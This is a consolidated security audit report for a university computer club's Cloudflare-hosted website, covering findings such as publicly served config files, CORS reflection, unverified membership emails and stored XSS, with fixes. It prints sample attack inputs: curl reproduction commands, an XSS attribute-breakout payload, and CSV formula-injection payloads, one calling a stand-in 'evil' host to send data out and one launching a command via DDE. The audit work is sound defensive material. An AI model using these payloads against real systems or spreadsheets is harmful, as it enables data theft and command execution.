# Security Audit Combined & Canonical Report 

> **File placement warning:** these reports listed real weaknesses and how to reproduce them. The combined report is intentionally not saved inside `Computer-Club/` because everything inside `Computer-Club/` is deployed verbatim to `https://ndubcc.pages.dev/` (the original audits confirmed that even `wrangler.toml` is publicly served). Do **not** move this file into `Computer-Club/` unless you want it published.

- **Source reports merged:** `docs/SECURITY-AUDIT-REPORT.md` (2026-10-02, post-remediation baseline), `docs/SECURITY-AUDIT-2026-10-04.md` (2026-10-04 deep critical-path audit + pre-deployment checklist), `docs/SECURITY-AUDIT-Target-moood.md` (2026-10-04), `docs/security-audit-10-10-26.md` (2026-10-09 final security & performance audit), `docs/security-audit-2026-10-13.md` (2026-10-13 change-focused audit), `docs/SECURITY-AUDIT-2026-10-28.md` (2026-10-28 full-stack audit & remediation, §33), and active reassessments (§26, 2026-10-14).
- **Date:** 2026-10-28 (latest repository-code updates, full-stack audit, and vulnerability fixes; §§30–33); historical OAuth/Maps credential follow-up added 2026-10-24 in §26. Public deployment and domain observations in §29 are dated 2026-10-23; the production probes in §26 remain dated 2026-10-14.
- **Target:** NDUBCC website + codebase + production deployment (`https://ndubcc.pages.dev`).
- **Type:** Authorized security assessment of the owner's own project (defensive, controlled, non-destructive).
- **Application code modified during the 2026-10-14 reassessment:** NO. A later repository-code remediation for SEC-003 is recorded in §27.

> **Note on reporting:** the combined file consolidates the historical source documents and appends the 2026-10-14 reassessment (§26; historical OAuth/Maps credential follow-up rechecked 2026-10-24), a 2026-10-22 SEC-003 repository-code update (§27), a 2026-10-23 PHP/Node.js vulnerability review (§28), a 2026-10-23 public deployment/domain check (§29), and 2026-10-24 Committee/Admin Users (§30) and admin activation/authentication (§31) updates. Older text is retained for traceability; §§27 and 31 are authoritative for current repository-code status on those controls, §28 for PHP/Node.js evidence, §29 for dated public endpoint observations, §30 for the reviewed Committee/Admin Users changes, and §26 remains the earlier production-probe record.

---

## 0. Executive Summary

The current runtime has strong baseline controls: parameterized SQL, server-side admin authentication/role checks, secure session cookies, and private member-media checks. This follow-up confirmed an actual Google OAuth web-client secret in two reachable historical commits and a Google Maps browser key in an old template commit. Neither credential value is reproduced here. The affected files are absent from the current tracked tree, and current non-example source/config contains no matching credential-shaped values; this does not establish that either credential was rotated, revoked, inactive, or restricted. Treat the OAuth secret as compromised until Google Cloud status is verified and the exposed secret is revoked/rotated. Treat the Maps key as a public browser credential whose use and restrictions require verification; absence from current source does not show it is disabled.

The current residual risk summary (latest repository-code review in §§27 and 31; production deployment not re-verified) is:

| Area | Finding |
|---|---|
| Membership applications | SEC-003's Google ID-token/email-ownership check is implemented server-side in the current repository; production deployment not verified |
| Admin authentication | PBKDF2 password hashes with legacy upgrade; pending invitations require single-use mailbox proof before password or Google sign-in; limiter fails closed on D1 errors |
| Admin password creation | Minimum 8 characters with letters + numbers; consider a longer passphrase / breached-password policy |
| Deployment exposure | `wrangler.toml` / `seed-admins.sql` / `schema.sql` / `migrations` were publicly served (fixed) |
| Rate limiting | Sensitive endpoints are throttled; limiter fails closed if D1 storage errors, so actions may be unavailable during an outage; production behavior unverified |
| API hardening | Current code uses a production/local CORS allowlist, generic top-level 500s, and CSV formula-prefix protection; production response behavior unverified |
| Security logging | Logged but no growth-bounding or retention tooling (fixed) |
| PHP2Shell (CVE-2026-109618/-109619) | Not applicable to the Pages/Workers deployment; tracked PHP shim removed from public output (§28) |
| Node.js October 2026 CVEs | Build/test toolchain pinned to patched Node.js v24.22.1; Workers production runtime is Cloudflare workerd, not the local Node runtime (§28) |
| Live deployment/domain | `ndubcc.pages.dev` serves the expected public site/API; `/api/admin/me` is 401 and `/wrangler.toml` is 404. Cloudflare account binding and any custom-domain origin remain unverified (§29) |

**Latest assessment:** the 2026-10-14 scoped probes found no unauthenticated admin bypass or private-media access. Later repository-code reviews remediated the SEC-003 membership ownership gap, upgraded password hashing, hardened limiter/CORS behavior, and added email ownership activation for new admin accounts. The 2026-10-24 review of Committee/Admin Users changes found safer delete-action rendering and confirmed that member-review/graduation audit details avoid membership primary keys (§30). Remaining items include production deployment verification, historical OAuth-secret rotation confirmation, and the accepted CSP-inline risk. Older sections are retained as dated audit history, not as current status.


---

## 1. Scope

| Component | Location | Audited |
|---|---|---|
| Static site (public) | `Computer-Club/*.html`, `pages/`, `programs/`, `assets/` | Yes |
| Admin dashboard | `Computer-Club/admin/*` (10 pages, `admin.js`, `admin.css`) | Yes |
| Serverless API router | `Computer-Club/functions/api/[[path]].js` | Yes (full read) |
| Web Push library | `Computer-Club/functions/lib/webpush.js` | Yes |
| Gmail API service | `Computer-Club/functions/lib/gmail.js` | Yes |
| QR / PNG encoder | `Computer-Club/functions/lib/qr.js` | Yes (dependency vendor) |
| Cleanup service | `Computer-Club/functions/lib/cleanup.js` | Yes |
| Middleware / headers / service worker | `_middleware.js`, `_headers`, `sw.js` | Yes |
| Database schema | `schema.sql`, `migrations/*.sql`, `seed-*.sql` | Yes |
| Execution scripts | `scripts/*.mjs`, `scripts/generate-vapid-keys.js` | Yes |
| Deployment config | `wrangler.toml`, `.dev.vars`, `.gitignore`, `.assetsignore` | Yes |
| Git repo | history, tracked files, secret-pattern scan | Yes |
| Production site | `https://ndubcc.pages.dev` (safe, low-volume dynamic tests) | Yes |

### What was not tested

- **Authenticated behaviour** (no admin credentials available to the auditor) — all authorization findings are from code review + static probes, not live sessions.
- **Live price/payment transactions** — not implemented; skipped per owner instruction.
- **Rate-limit load testing / DoS at scale** — restricted, out of scope.
- **Cloudflare dashboard settings** (WAF rules, HSTS toggle, Page Shield, Access) — no dashboard access; only repo-level configuration audited.
- **R2/D1 consoles** — no credentials; database contents and storage buckets never read or modified.

---

## 2. Threat Model & Assumptions

- Attackers can reach `https://ndubcc.pages.dev` and `https://ndubcc.pages.dev/*/api/*` unauthenticated. Anything behind `/api/admin/*` requires a valid session cookie.
- The attacker does **not** have administrative access to Cloudflare, the D1 console, or the R2 bucket.
- Current deployment secrets are intended to live in Cloudflare Worker secrets / ignored `.dev.vars` / Google Cloud console. A later history scan (§26) found a historical Google OAuth client secret in Git history; it must be treated as exposed until rotation is confirmed.
- As of this pass, the Google OAuth client ID is no longer hardcoded in `Computer-Club/wrangler.toml`; it is supplied as a Pages secret and mirrored to the client only through `/api/admin/config` (public exposure is intentional for Google Sign-In).
- Local secret files (`.dev.vars`, `.env*`) are covered by `.gitignore`.
- All `D1` queries are `prepare().bind().run()` with bound parameters; dynamic SQL, if any, is assembled only from whitelisted literal column names.
- HTML rendering in admin views is done through an explicit `esc()` helper; `innerHTML` is used only where the value has been escaped.

---

## 3. Methodology

- **Static analysis:** full read of the API router and all supporting libraries; grep sweeps for secrets, `innerHTML` sinks, dynamic SQL, `eval`, `new Function`, `child_process`, `sqlite3` direct calls, and hardcoded URLs.
- **Dynamic analysis (safe, controlled):** header inspection, unauthenticated auth-boundary probes (expect 401/403 only), sensitive-path checks, CORS preflight reflection test, uniform error-message check, open-redirect/SSRF sweep on public endpoints, public payload field review. No data-creating, destructive, or high-volume requests were made.
- **Configuration review:** `_headers`, `_middleware.js`, `wrangler.toml`, cookie flags, `robots.txt` / `sitemap.xml`.
- **Git review:** full tracked-file list, secret-pattern scan across recent history, `.gitignore` / `.assetsignore` audit.
- **OWASP Top 10 (2021)** used as the checklist frame (§4).

---

## 4. Attack Surface Map

```
Visitor / Browser
  │
  ├─ Static pages (index, events, verify, joinnow, admin login)   [public]
  ├─ POST /api/membership            (application + 3 file uploads) [public, unauth]
  ├─ POST /api/membership/next-club-id                              [public, unauth]
  ├─ POST /api/contact               (message + weak bot trap)      [public, unauth]
  ├─ GET  /api/public/*              (events, committee, highlights)[public]
  ├─ GET  /api/verify/<token>        (QR check)                     [public]
  ├─ GET  /api/verify/photo/<token>  (member photo, active cards)   [public, token-gated]
  ├─ GET  /api/files/*               (R2 proxy)                     [public except members/*]
  │
  ├─ POST /api/admin/login / google  (session issuance)             [public]
  │
  └─ /api/admin/*  (cookie session, role checks in code)
        ├─ users (super_admin), committee, highlights, events
        ├─ membership (review, edit, export CSV/XLSX, bulk, idcard, delete)
        ├─ messages, push/subscribe|unsubscribe|test, heartbeat
        └─ change-password / forgot-password / verify-reset-otp / reset-password
                    │
        ┌───────────┴────────────┐
        D1 (users, sessions, committee,
            highlights, events, membership,
            membership_verifications,
            contact_messages, push_subscriptions,
            security_log, rate_limits, app_config,
            event_email_templates, email_log, …)
        R2 (members/<clubId>/, events/<codeId>/, committee/, highlights/)
```

---

## 5. Findings Summary

### Residual findings (repository status as of 2026-10-24; supersedes older status rows below)

| ID | Finding | Severity | Current status |
|---|---|---|---|
| SEC-001 | Internal config/schema/seed files publicly served | MEDIUM (historical) | Middleware blocklist returns 404 in current code; live deployment not freshly checked |
| SEC-002 / CORS-PREVIEW-01 | Credentialed CORS allowed broader origins | MEDIUM / LOW (historical) | Current code allows production and explicit localhost only; production deployment not freshly checked (§31) |
| SEC-003 | Membership application email ownership | HIGH (historical) | Remediated in current repository code; production deployment not verified (§27) |
| SEC-005 | Admin passwords use single-round salted SHA-256 | MEDIUM (historical) | Remediated in repository code with PBKDF2-SHA-256 (310,000 iterations); legacy hashes upgrade on successful login. Production deployment unverified (§31) |
| SEC-006 / RATE-FAILOPEN-01 | Brute-force controls and D1 rate-limiter outage behavior | MEDIUM / LOW (historical) | Rate limits cover login and sensitive flows; D1 errors now fail closed. Availability impact and deployment unverified (§31) |
| SEC-008 | Spreadsheet formula injection | MEDIUM (historical) | Common formula-leading characters are neutralized in CSV/XLSX exports; exotic parsing behaviors remain a low-priority compatibility check |
| SEC-009 | Raw API error disclosure | LOW (historical) | Top-level unexpected errors return generic responses with correlation IDs; details remain in server logs |
| ADMIN-ACTIVATION-01 | New admin account could be claimed without proving mailbox ownership | HIGH (prevented in current code) | Super Admin invitation is single-use, hash-stored, expires in seven days; password/reset/Google sign-in reject pending users. Deployment, D1 migration, and live email delivery are unverified (§31) |
| HIST-SECRET-01 | Google OAuth web-client secret committed in reachable Git history | MEDIUM — **Rotated (maintainer-confirmed 2026-11-02)** | Secret was present in two historical credential JSON blobs; absent from current tracked files. The maintainer rotated the client secret in Google Cloud and updated the Gmail OAuth secret in Cloudflare. The old value remains in Git history and is revoked. |
| HIST-KEY-01 | Google Maps browser API key committed in a historical template | LOW / configuration | Confirmed in an old Google Maps JavaScript URL; template absent from current tree. Key activity, restrictions, quota, and usage cannot be verified locally. Review in Google Cloud; apply HTTP-referrer + API restrictions and quotas, rotate/revoke if unrestricted or unexpected |
| XSS-NEWS-01 | Stored XSS on the public News page: post JSON embedded in an inline `onclick` attribute | HIGH (fixed) | Fixed in repository code: cards pass only a list index, and the News modal only links `http(s)` external URLs; regression test `tests/test-highlights-news-xss.mjs`. Production deployment not yet verified (§32).|
| CSP-INLINE-01 | CSP permits inline scripts | MEDIUM / defense-in-depth | Accepted architecture limitation; nonce/hash migration is separate work requiring compatibility tests |

**Verified current controls:** CORS rejects unlisted origins (no ACAO header), top-level API errors are generic, current CSV exports prefix common formula-leading characters, pending admin accounts cannot sign in through password or Google before activation, admin probes are unauthenticated 401, private member files are 401, and internal deployment files are 404. No Critical finding was confirmed in this scoped pass. These counts are not a substitute for authenticated or platform-dashboard testing.

*Note: the third source (Target-moood) listed 20 findings (SEC-001..SEC-020) with 0 Critical, 1 High, 7 Medium, 7 Low, 5 Info. The consolidated findings below fold the post-remediation baseline into the deeper 2026-10-04 audit; the same control areas are covered and all items with open statuses are marked.*

---

## 6. Detailed Findings

> **Historical-status note:** The detailed SEC-001–SEC-020 text below records findings and remediation state at the dates stated in those sections. §26 is the dated 2026-10-14 production-probe record; §27 is authoritative for the later SEC-003 repository-code status. Do not interpret an older “Open” label as a fresh finding without checking the dated updates.

### SEC-001 — Internal config, schema and seed files were publicly served (MEDIUM · Historical; blocked in current repository code)

**Affected component:** Deployment output (Cloudflare Pages Git integration), `Computer-Club/` root files.

**Description:**
- The Pages project deploys the directory as-is (`pages_build_output_dir = "."`).
- `.assetsignore` only applies to direct `wrangler pages deploy` uploads — the site is served by Git integration, so these files were live:

| URL | Status | Contents |
|---|---|---|
| `/wrangler.toml` | **200** | D1 database UUID, R2 bucket name, public base URL, Google client ID |
| `/seed-admins.sql` | **200** | **Real production admin email addresses** (`superadmin@ndub.edu.bd`, `admin@ndub.edu.bd`) + login URL |
| `/schema.sql`, `/migrations/*.sql` | **200** | Complete table/column layout of the database |
| `/.assetsignore` | **200** | Confirms the deploy-exclusion list is not being applied |

**Impact:** No direct compromise (no secrets in these files), but it hands an attacker the exact schema, internal resource identifiers, and — worst — the **admin login usernames**, enabling targeted password spraying (which SEC-006 makes cheap) and precision phishing.

**Reproduction:** `curl -s -o /dev/null -w "%{http_code}" https://ndubcc.pages.dev/seed-admins.sql` → `200` (same for the others).

**Why it happens:** Git-integrated deploys publish the whole output directory; `.assetsignore` is honoured only by `wrangler pages deploy` direct uploads.

**Recommended fix:**
1. Move `seed-*.sql`, `schema.sql`, `migrations/`, `.dev.vars`-adjacent files, `Templates/`, test pages to a directory **outside** `Computer-Club/` (e.g. repo-root `ops/`), or
2. Add a Cloudflare WAF rule returning 404 for `http.request.uri.path in {"/wrangler.toml" "/seed-admins.sql" ...}` as a stopgap.
3. Rename admin seed comments to redacted emails.

**Verification after fix:** all five URLs return 404.

### SEC-002 — CORS previously reflected broad origins with credentials on `/api/*` (MEDIUM · Historical; narrowed in current repository code)

**Affected component:** `functions/api/[[path]].js` — shared `cors` header object used by every JSON response and file response.

**Evidence:**

```js
const cors = {
  'Access-Control-Allow-Origin': request.headers.get('Origin') || '*',
  'Access-Control-Allow-Credentials': 'true',
  ...
};
```

**Live proof (preflight from a foreign origin):**

```
access-control-allow-origin: https://evil.example
access-control-allow-credentials: true
```

**Impact:** Any website may read responses from any NDUBCC API endpoint with the visitor's cookies **if the browser sends them**. Today that is blocked because the session cookie is `SameSite=Lax` (cross-site `fetch/XHR` never sends Lax cookies) — so this is currently a **defence-in-depth failure, not an active bypass**. But it violates the design rule "do not rely on SameSite alone": any future change (cookie policy, subdomain, a non-Lax cookie, a browser extension) turns this into a full authenticated-read cross-origin hole, including super-admin data.

**Recommended fix:** replace reflection with an allowlist:

```js
const ALLOWED = ['https://ndubcc.pages.dev'];
const origin = request.headers.get('Origin');
const corsOrigin = !origin ? '*' : (ALLOWED.includes(origin) ? origin : null);
// omit ACAO entirely (don't echo) when corsOrigin is null
```

Drop `Allow-Credentials: true` for public endpoints; keep it only where cookies are needed.

**Verification after fix:** preflight from a foreign origin returns no ACAO echo; the admin dashboard still works from the real origin.

### SEC-003 — Membership submission required no proof of email ownership (HIGH · Historical finding; confirmed in 2026-10-14 code, remediated in repository 2026-10-22)

**Affected component:** `joinnow.html` (client "verification") + `POST /api/membership` (server).

**Historical description (code state observed 2026-10-14):**
- At that time, the client "verified" by decoding the Google sign-in JWT payload **in the browser with `atob`** and storing the email in a JS variable (`joinnow.html`) — a client-side variable only.
- At that time, the server endpoint accepted **any** string matching `*@student.ndub.edu.bd` / `*@ndub.edu.bd` **with no token, no OTP, no session, no Google validation at all**:

```js
// POST /api/membership — the only email check:
if (!/^(.*@student\.ndub\.edu\.bd|.*@ndub\.edu\.bd)$/.test(email))
  return err(403, 'Registration requires an NDUB email');
```

(Unauthenticated reachability confirmed live: the endpoint responds `400 … required` to a POST with missing fields — no auth challenge.)

**Impact at the time:** Anyone (script, not just a person) could:
- submit applications impersonating any NDUB email/student ID, subject to the existing rate limit,
- upload files in each submission into R2 under `members/<clubId>/`,
- trigger admin push notifications per submission (noise/fatigue → real alerts get ignored).

This was the highest-value finding then because it defeated the primary identity gate of the product's core workflow. The current repository status is recorded in §27.

**Historical reproduction (documented in the original audit; not executed against production):**

```bash
curl -X POST https://ndubcc.pages.dev/api/membership \
  -H 'Content-Type: application/json' \
  -d '{"email":"someone@student.ndub.edu.bd","full_name":"X","student_id":"0692230005101005","semester":"Fall-26","batch":"CSE-26"}'
```

Expected secure behaviour at the time: rejection unless a server-verified token proves mailbox ownership. The current implementation described in §27 enforces this.

**Recommended fix (choose a level):**
1. **Minimum:** require the same Google sign-in *server-side* — send the Google ID-token credential with the application and verify it with the existing `verifyGoogleCredential()` (the code already has a correct verifier for admin login); bind `email` to the token's `email` claim.
2. **Better:** OTP-to-email flow (send code to the NDUB address, require it on submit, store hash + expiry, single-use, rate-limited) — no email-sending infra exists today, so option 1 is the pragmatic first step.
3. Add Turnstile + rate limits regardless (see SEC-006).

**Historical status (2026-09-25):** the owner accepted this risk. **Current status (2026-10-22): REMEDIATED IN REPOSITORY CODE.** The join form now submits the Google ID token; `POST /api/membership` validates its RS256 signature against Google's JWKS and checks audience, issuer, expiry, `email_verified`, an allowed NDUB domain, and exact equality between the verified and submitted email. The token is not stored. Focused tests cover valid, tampered, expired, wrong-audience/issuer, unverified, non-NDUB, and mismatched-email tokens. Production deployment was not verified.

**Verification after fix:** `POST /api/membership` without a valid credential/token returns 401/403; with it, the submitted email must equal the verified one.

### SEC-004 — No duplicate-application control; UNIQUE collision → raw 500 (MEDIUM · High confidence · Fixed)

**Affected component:** `POST /api/membership`.

**Description:**
- There is **no check** for an existing application by email or student ID before INSERT.
- `membership_id` is the *derived* Club ID (`CC<admission><expiry><batch><last5 of student id>`), which is UNIQUE. So the **same** student + semester + batch is accidentally blocked — by the UNIQUE constraint only, and the failure surfaces as an unhandled exception → `500 "Server error: UNIQUE constraint failed: membership.membership_id"` (see SEC-009) instead of a friendly 409.
- Any **different** semester/batch input yields a **different** club_id → the same person can open many applications freely.
- Two concurrent identical submissions race to the same INSERT (D1 UNIQUE resolves it for identical inputs only).
- Frontend mismatch: `joinnow.html` submits `student_id + semester + batch`, so the same student re-submitting (e.g. correcting a typo, or re-applying) was treated as a new applicant. The admin bulk-entry route already did `student_id`-based dedup (409), but the public flow did not.

**Impact:** duplicate/spam applications; confusing 500s for honest users; inconsistent data for admins; and the raw error leaked DB details (SEC-009).

**Recommended fix:** before INSERT, `SELECT id FROM membership WHERE email = ? OR student_id = ?` → return friendly `409 already applied`; optionally add a UNIQUE index on `student_id` if business rules allow one membership per NDUB ID (bulk entry already treats `student_id` as unique — public flow should match). Wrap the INSERT in try/catch mapping UNIQUE → 409.

**Fix applied (this audit):** Added a server-side duplicate-application guard at the top of `POST /api/membership`, **before** Club ID generation and INSERT. It matches on **email OR student_id** (`SELECT id FROM membership WHERE email = ? OR student_id = ? LIMIT 1`). Any match returns `409` with a clear message: the applicant is told they already applied as that email/Student ID and, if re-applying for a different semester/batch, to contact the club (their previous application was not rejected and is still under review). Returns `400` for missing fields and `403` for non-NDUB emails as before.

**Verification after fix:**
- `POST /api/membership` without a valid credential/token returns 401/403;
- a second submission with the same email or Student ID returns `409` with a friendly message;
- a submission with a different semester/batch but the same email/Student ID also returns `409` (no new row, no new Club ID);
- malformed/odd data still returns `400`, never a `500`.

### SEC-005 — Password hashing scheme (MEDIUM · legacy issue remediated in current repository code)

**Affected component:** `hashPassword()` / `verifyPassword()` in `Computer-Club/functions/api/[[path]].js`.

**Historical issue:** passwords previously used one round of salted SHA-256 (`s1$...`), which was too fast for password storage if the D1 hash table were exposed.

**Fix in current repository code:** new and changed passwords use WebCrypto PBKDF2-HMAC-SHA-256 with 310,000 iterations, a fresh 16-byte cryptographic salt, and a 256-bit derived key (`pbkdf2$310000$<salt-hex>$<hash-hex>`). Verification validates the serialized fields/iteration range and compares derived hex values without early-exit on the secret bytes. Legacy `s1$` hashes continue to verify and are replaced with PBKDF2 on the next successful password login using a conditional update, so concurrent password changes are not overwritten.

**Limitations:** PBKDF2 is not memory-hard; Argon2id remains a possible future improvement if an appropriate Workers-compatible implementation is selected and measured. No password database was accessed. Local code checks do not prove the patch is deployed.

### SEC-006 — Rate limiting / brute-force (MEDIUM · High confidence · Fixed; limiter now fails closed)

**Affected endpoints (all unauthenticated):** `POST /api/admin/login`, `POST /api/membership`, `POST /api/contact`.

**Description:** Before 2026-09-25 there was **no rate limiting anywhere**. An attacker could:
- guess admin passwords without limit (combined with SEC-001's published usernames, this is the realistic takeover path),
- spam `POST /api/membership` and upload 45 MB of attacker files per request,
- spam `POST /api/contact` — the only defence was a JS-filled honeypot field (`ndubcc_contact_ts`), trivially bypassed by any scripted client.

**Status:** **FIXED** (2026-09-25). A D1 fixed-window rate limiter (`rate_limits` table, `rateLimited()` helper) is now wired into the sensitive unauthenticated endpoints:
- `POST /api/admin/login` — 10 attempts / 10 min / IP → `429`
- `POST /api/membership` — 10 attempts / 10 min / IP → `429` (plus magic-byte upload validation, SEC-014)
- `POST /api/contact` — 10 attempts / 10 min / IP → `429` (the honeypot is retained as a secondary control)

The limiter runs an opportunistic cleanup of stale windows on a small random fraction of calls. Its original fail-open behavior was changed in repository code on 2026-10-24: D1 errors now return “limited” and protected requests are denied. This can reduce availability during a limiter/database outage; see §31.

**Later 2026-10-04 checklist (out of sync with the 09-25 rates):** login 5/min, forgot-password 3/hour, verify-reset-otp 20/hour, reset-password 5/10min, verify 300/10min, rsvp 30/hour, contact 10/hour.

### SEC-007 — Stored XSS via admin-authored fields (MEDIUM · High confidence · Fixed)

**Affected components:**
- `assets/js/event-render.js:135` — `src="${o.image}"` inserted **unescaped** into an HTML attribute: a crafted overview image URL like `x" onerror="…` executes script on the public event page and in admin previews.
- Any other place admin-authored markdown/HTML is re-rendered into *other admins'* sessions.

**Impact:** a normal `admin` (or a compromised admin session) can persist script that runs when a **super_admin** views the event — session-cookie theft is blocked (HttpOnly), but actions performed in-page (admin creation, membership deletion, CSV exfiltration via the logged-in browser) are not. This is a **privilege-escalation pivot**, hence MEDIUM despite requiring admin authorship.

**Status:** **FIXED** (2026-09-25). The overview image URL is now escaped with the same `P.esc()` helper used everywhere else, and the codebase now follows the rule "every interpolated value in an HTML template gets `esc()`".

**Verification after fix:** an event overview image value containing `"` renders inert (escaped), no script execution.

### SEC-008 — CSV export: spreadsheet formula injection (MEDIUM · Historical; common vectors mitigated in current code)

**Affected component:** `GET /api/admin/membership/export` — `esc()` only quotes cells containing `",\n`; values beginning with `=`, `+`, `-`, `@` are emitted raw. Applicant-controlled fields (full name, contact, interests…) can therefore become active formulas (`=WEBSERVICE("https://evil/?")&A1`, `=cmd|'/c calc'!A0`) when an admin opens the CSV in Excel/LibreOffice.

**Recommended fix:** prefix dangerous leading characters with `'` (or a tab) when `/^[=+\-@\\t\\r]/` matches, in addition to existing quoting.

**Verification after fix:** a member named `=1+1` exports as literal text, not a formula.

**Later note (2026-10-04, §18.4):** CSV exports already apply `csvEsc` in both exports; the open item is a hardening note, not an unresolved exploit.

### SEC-009 — Raw exception messages returned to clients (LOW · Historical; generic top-level errors in current code)

**Affected component:** the outer catch-all in `functions/api/[[path]].js`:

```js
} catch (e) {
  console.error('API error', e);
  return err(500, 'Server error: ' + (e.message || 'unknown'));
}
```

D1 error strings (e.g. `UNIQUE constraint failed: membership.membership_id`, type errors) are exposed to any client that triggers them; a couple of routes also `Number()` route segments without NaN guards, letting non-numeric ids produce 500s.

**Recommended fix:** return a fixed `"Server error"` body (keep the detail in `console.error`), and return 400 for non-numeric ids on all `:id` routes.

**Later note (2026-10-04, §18.4):** the top-level catch now returns `'Server error: ' + (e.message || 'unknown')`, which still includes `e.message` for admin debugging; consider a generic message in production with the real message in the security log only.

### SEC-010 — Missing security headers (LOW · Resolved)

**Severity:** LOW (resolved) · Confidence: Confirmed (live header inspection).

**Current production headers (homepage):** only `X-Content-Type-Options: nosniff` and `Referrer-Policy: strict-origin-when-cross-origin` (Cloudflare defaults). Missing: `Content-Security-Policy`, `Frame-ancestors`/`X-Frame-Options`, `Permissions-Policy`, COOP/COEP; HSTS depends on an unverified Cloudflare dashboard toggle.

**Impact:** the admin dashboard can be framed (clickjacking of its buttons); XSS blast-radius is larger without CSP; no protocol-downgrade protection statement.

**Status:** **FIXED** (2026-09-25). `_headers` now delivers the full policy set on every static response:

```
X-Frame-Options: SAMEORIGIN
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: geolocation=(), camera=(), microphone=(), payment=(), usb=(), interest-cohort=()
Strict-Transport-Security: max-age=31536000; includeSubDomains
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline' 'wasm-unsafe-eval'
  https://cdn.jsdelivr.net https://cdnjs.cloudflare.com https://code.jquery.com
  https://accounts.google.com; style-src 'self' 'unsafe-inline'
  https://cdn.jsdelivr.net https://cdnjs.cloudflare.com https://fonts.googleapis.com;
  font-src 'self' data: https://fonts.gstatic.com https://cdnjs.cloudflare.com
  https://cdn.jsdelivr.net; img-src 'self' data: https:; media-src 'self' https:;
  connect-src 'self' https://accounts.google.com; frame-src 'self'
  https://accounts.google.com https://www.google.com https://www.youtube.com;
  frame-ancestors 'self'; base-uri 'self'; form-action 'self'; object-src 'none';
  worker-src 'self'
```

`functions/_middleware.js` also applies `Cache-Control: no-store`, `X-Frame-Options` and a strict JSON-only CSP to `/api/*` and `/admin` responses.

### SEC-011 — Outdated / unpinned CDN libraries, no Subresource Integrity (LOW · Resolved)

**Facts:** `package.json` does not exist (zero build deps — nothing to `npm audit`). All third-party code loads from CDNs, in inconsistent versions, with **no `integrity=` attribute** on any page:

| Library | Version | Pages | Note |
|---|---|---|---|
| jQuery | **3.4.1** | 35 | Known XSS advisories fixed in 3.5.0 (CVE-2020-11022/-11023) |
| Bootstrap JS | 5.0.0 **and** 5.3.2 | 29 / 20 | Version split; 5.0.0 predates later component fixes |
| Font Awesome CSS | 5.10.0 | 45 | Old, cosmetic risk only |
| jsPDF / html2canvas / Masonry | various | 3 | unpkg/jsdelivr |

**Impact:** a compromised CDN (or a future malicious version) delivers script on every page, including admin pages — full site compromise. Version skew also causes behaviour differences.

**Status:** **FIXED** (2026-09-25). Third-party libraries are now self-hosted under `/assets/lib/` (the `_headers` file already long-caches that path), and the CSP allowlist in `_headers` was narrowed to the verified self-hosted set. This removes external script dependency entirely.

### SEC-012 — Public events API exposes admin email and internal keys (LOW · Resolved)

**Description:** `GET /api/public/events` returned `SELECT *` including `created_by` (admin email), `banner_key/image_key/resource_key` (internal R2 paths). The highlights public endpoint already did this right (explicit column list, no `created_by`).

**Status:** **FIXED** (2026-09-25, with same-day regression fix). Public events list and detail queries now select from `EVENT_PUBLIC_COLS`, a 15-column whitelist: `id, slug, title, category, status, event_date, banner_key, image_key, overview, resources_title, resource_key, speaker_name, speaker_title, duration_text, participants_count`. `created_by` and `created_at` never leave the server; R2 keys stay because the frontend builds `/api/files/…` URLs from them. (Lesson: syntax checks pass on an unresolved identifier — each new endpoint was verified against a deployed/miniflare instance before closing.)

### SEC-013 — Weak / inconsistent admin password policy (LOW · Resolved)

**Facts:** super admin may create admins with **6-character** passwords via `POST /api/admin/users`, while self-service change requires 8. No complexity/compromised-password check, no expiry, no 2FA.

**Status:** **FIXED** (2026-09-25). Self-service password change now requires **8+ chars with letters + numbers**, enforced client-side *and* server-side; the admin creation flow was aligned to the same policy.

### SEC-014 — Upload validation relies on declared MIME only (LOW · Resolved)

**Facts:** all uploads (public membership: PDF/photo/signature; admin: committee/highlight/event images, PDFs) check `file.type` (client-declared) and size (15 MB). No magic-byte sniffing. SVG is correctly excluded, which prevents the worst same-origin script vector.

**Status:** **FIXED** (2026-09-25). Uploads are now validated against their magic bytes (PNG/JPEG/GIF/WebP/PDF signatures) before being written to R2; declared MIME is only a pre-filter.

### SEC-015 — No security event logging / monitoring (LOW · Resolved)

**Facts:** failed admin logins, 403 role violations, and delete operations were not logged anywhere searchable (only `console.*` inside the ephemeral Worker).

**Status:** **FIXED** (2026-09-25). A `security_log` D1 table (timestamp, event, ip-hash, path, detail) is appended from login-failure / forbidden / destructive-action paths, and super-admins can view it (latest 200 rows). Client IPs are stored as salted SHA-256 hashes (correlation without raw personal data), and logging is fire-and-forget.

### SEC-016 — Club IDs are deterministic (accepted)

`CC<admYear><expYear><batchYear><last5 of student id>` is derivable and guessable by design. This is fine because QR verification is keyed to an independent 100-bit random token (`vfy_…`), stored only as a SHA-256 hash. **Do not** ever switch verification to club IDs. No action.

### SEC-017 — Test/dev artefacts deployed (Resolved)

`Templates/` test pages and stray HTML (e.g. `apptest`) were reachable (redirect/200). Pruned from the deploy folder with SEC-001's fix. No secrets found in them.

### SEC-018 — Payment / transaction-ID system (deferred)

Not implemented; owner instructed to skip. Note for later: when it is built, the transaction ID must be validated server-side, single-use, and bound to the verified email (the current offline `payment_status` bookkeeping on the membership row is admin-only and out of scope). Everything in SEC-003/004 will matter even more then.

### SEC-019 — `robots.txt` / `sitemap.xml` absent (Resolved)

Minor: search engines will crawl `/admin/` links. Added `robots.txt` (disallow `/admin/`, `/api/`) and `sitemap.xml`. Mostly hygiene; the login page is not secret and APIs are auth-gated.

### SEC-020 — Presence data exposure review (accepted)

`last_seen_at` is returned only to the super admin (users list) and to the admin about the themselves (`/api/admin/me`). Verified no public endpoint leaks it. Design accepted.

---

## 7. Authentication Findings

- Session tokens: 192-bit random, `HttpOnly` + `Secure` + `SameSite=Lax`, 7-day expiry — **good**.
- Google sign-in (admin login): full RS256 verification against Google JWKS with audience/issuer/expiry/`email_verified` checks — **good**. Photo URL restricted to `googleusercontent.com` — good.
- Password change invalidates other sessions; logout deletes the session row — **good**.
- CSRF on state-changing admin forms: the admin login page and the OTP flows use `SameSite=Lax` cookies; the dashboard forms use `<form>` with standard same-origin behaviour — no cross-site `fetch` is used to mutate state.

**Historical open items:** fast hashing (SEC-005), rate limiting (SEC-006), and weak creation policy (SEC-013) were noted at the time of that source audit; later code status is documented in §31. No admin MFA is implemented (roadmap).

---

## 8. Authorization Findings

